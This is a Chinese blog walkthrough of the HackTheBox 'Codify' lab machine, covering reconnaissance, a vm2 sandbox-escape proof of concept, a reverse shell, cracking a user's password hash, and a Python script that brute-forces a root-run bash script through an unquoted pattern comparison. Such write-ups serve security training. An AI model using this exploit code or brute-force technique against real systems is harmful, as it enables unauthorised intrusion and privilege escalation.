---
title: HTB靶机-codify
published: 2023-11-12T14:58:08+08:00
category: 网络安全
tags:
  - 靶机实战
  - 渗透测试
draft: false
publish: true
series: "HTB 靶机复盘"
---

## 连接并检查稳定性

![image-20231112150351605](https://image.icewindy.cn/2023/11/e649170f28c540a2dc2e2722f67992c0.png)

## 信息收集

### tcp端口扫描

![image-20231112150942281](https://image.icewindy.cn/2023/11/bf8728a12ba84aed4ed5cbba54fd3f96.png)

22 80 3000 8080开放，进行详细扫描

![image-20231112151036438](https://image.icewindy.cn/2023/11/92a1f7b027f22837711c2c67d431674a.png)

### udp扫描

![image-20231112151112032](https://image.icewindy.cn/2023/11/00a1b3856ea03a8f70af4ddc83fde55e.png)

没有有用价值的内容

## web网页尝试

首先我们需要在hosts文件中添加一行记录

![image-20231112151738669](https://image.icewindy.cn/2023/11/7202470825bfe94f4545007324e914ff.png)

访问查看网页

![image-20231112151837700](https://image.icewindy.cn/2023/11/e519db8baed0c48a0e11b190b8d0b8c0.png)

发现是个nodejs代码沙盒测试环境。点开about us页面

![image-20231112151933539](https://image.icewindy.cn/2023/11/b1802a9bd29f5afd8c84cfe9bd769e3e.png)

我们发现是基于vm2的库搭建的沙盒，并且超链接给出了我们vm2的版本信息

![image-20231112195849580](https://image.icewindy.cn/2023/11/eb2203f84d9b402f2cc5bc5b312b13ff.png)

对于沙盒类的代码执行，我们很容易想到的是沙盒逃逸类的漏洞，我们可以去检索一下vm2相关的沙盒逃逸类的漏洞，以"vm2 sandbox escape vulnerability"类似的关键词在搜索引擎检索

![image-20231112202206562](https://image.icewindy.cn/2023/11/ca7f0bc495d5383b5732578e0ef054be.png)

检索到一个漏洞，并且版本符合3.9.16。打开利用的poc[Sandbox Escape in vm2@3.9.16 (github.com)](https://gist.github.com/leesh3288/381b230b04936dd4d74aaf90cc8bb244)

```javascript
const {VM} = require("vm2");
const vm = new VM();

const code = `
err = {};
const handler = {
    getPrototypeOf(target) {
        (function stack() {
            new Error().stack;
            stack();
        })();
    }
};
  
const proxiedErr = new Proxy(err, handler);
try {
    throw proxiedErr;
} catch ({constructor: c}) {
    c.constructor('return process')().mainModule.require('child_process').execSync('touch pwned');
}
`

console.log(vm.run(code));
```

## 利用漏洞拿到反弹shell

我们找到这个漏洞后，先来尝试一下能否使用

![image-20231112202424869](https://image.icewindy.cn/2023/11/7b227564cc706bce3a46f379ab90b846.png)

接下来我们要编写反弹shell利用，这里我尝试了直接利用bash -i，似乎没奏效，因此我们改变思路，利用curl web服务器内容后管道执行。首先要编写一个index.html文件，在里面编写成反弹shell的脚本

![image-20231112202847512](https://image.icewindy.cn/2023/11/cb851d2b00857f237b3eb907ea2b15f1.png)

接着使用python提供的简易web服务器，将这个内容放到我们的本地web服务器上

![image-20231112202915654](https://image.icewindy.cn/2023/11/02e94ed1eb773e28d06e9984bffaad10.png)

编写远程执行的指令，并开启监听

![image-20231112203149681](https://image.icewindy.cn/2023/11/a5143fa2faaaca44201019ddc2cd36b4.png)

成功拿到shell。通过ifconfig可以验证得知，确实为目标靶机。

但是这个用户权限似乎非常受限，大部分目录都无法进入。既然是这个用户执行的web页面，也许可以到web页面的目录下面看看。

进入到/var/www/contact下，发现一个db文件，并且具有查看的权限，我们在里面找到了joshua用户的密码哈希

![image-20231112203654417](https://image.icewindy.cn/2023/11/5cc1757a4089fb34f61d00688ef51c1e.png)

直接使用jonh进行hash爆破

![image-20231112204150191](https://image.icewindy.cn/2023/11/1036e1890dd124677298694bce97a724.png)

得到密码为spongebob1，利用这个密码我们尝试进行ssh登录

![image-20231112204313288](https://image.icewindy.cn/2023/11/619be2cb02f128dbe81e064fcaf92344.png)

成功进入，并拿到userflag

![image-20231112204356093](https://image.icewindy.cn/2023/11/fe614b36a13c7c4e687ae5879f7f2b1e.png)

看看这个用户的sudo的权限有那些

![image-20231112204731906](https://image.icewindy.cn/2023/11/b4ef38f28f2f2b17ea24c4ec8789fa15.png)

## 通过mysql-backup.sh拿到root权限

![image-20231112205208018](https://image.icewindy.cn/2023/11/5a723d9ee5594a85a7513b99ce4d7d93.png)

这个是`mysql-backup.sh`，以下是chatgpt的代码解读

1. **变量定义**:

   - `DB_USER="root"`: 定义数据库用户名为`root`。
   - `DB_PASS=$(/usr/bin/cat /root/.creds)`: 从`/root/.creds`文件中读取数据库密码，并将其存储在`DB_PASS`变量中。

2. **密码确认**:

   - `read -s -p "Enter MySQL password for $DB_USER: " USER_PASS`: 以安静模式（不显示输入）提示用户输入MySQL的密码，并将输入存储在`USER_PASS`变量中。
   - `if [[ $DB_PASS == $USER_PASS ]]; then ... else ... fi`: 检查用户输入的密码是否与存储的密码匹配。如果匹配，则继续执行脚本；如果不匹配，则显示错误消息并退出脚本。

3. **创建备份目录**:

   - `BACKUP_DIR="/var/backups/mysql"`: 定义备份目录的路径。
   - `/usr/bin/mkdir -p "$BACKUP_DIR"`: 创建备份目录，如果目录已经存在，则不会报错。

4. **获取数据库列表并进行备份**:

   - `databases=$(/usr/bin/mysql -u "$DB_USER" ... -e "SHOW DATABASES;" | /usr/bin/grep -Ev "(Database|information_schema|performance_schema)")`: 运行MySQL命令来获取数据库列表，排除系统数据库。

   - for db in $databases; do ... done

     : 对于获取的每个数据库，执行以下操作：

     - 打印正在备份的数据库名称。
     - 使用`mysqldump`命令备份数据库，并将输出压缩成`.gz`格式保存在指定的备份目录下。

5. **完成备份后的操作**:

   - 打印所有数据库备份成功的消息。
   - 更改备份目录的所有者为`root`用户和`sys-adm`组。
   - 设置备份目录的权限为774（用户和组具有读、写、执行权限，其他人有读权限）。

6. **脚本结束**:

   - 打印完成消息。

这里的脚本有一个不安全的点，在变量比较时未使用引号

[shellharden/how_to_do_things_safely_in_bash.md at master · anordal/shellharden (github.com)](https://github.com/anordal/shellharden/blob/master/how_to_do_things_safely_in_bash.md)

![](https://image.icewindy.cn/2023/11/b4650655db04f7fc1b514c5b15de777d.png)

在`==`的左边没有使用双引号的话，会让bash认为是在执行模式匹配，而不是字符串匹配。这将会导致可以利用 `{valid_password_char}{*}` 这样的模式进行匹配比较。对此我们可以使用脚本对该sh爆破。利用大佬编写的python脚本对其进行爆破

```python
import string
import subprocess
all = list(string.ascii_letters + string.digits)
password = ""
found = False

while not found:
    for character in all:
        command = f"echo '{password}{character}*' | sudo /opt/scripts/mysql-backup.sh"
        output = subprocess.run(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True).stdout

        if "Password confirmed!" in output:
            password += character
            print(password)
            break
    else:
        found = True
```

![image-20231112205505385](https://image.icewindy.cn/2023/11/7ef173a169d5db31e7f0d2754ae9102f.png)

拿到root权限

![image-20231112205537978](https://image.icewindy.cn/2023/11/33665c6c60103b983a142f10807db0a5.png)
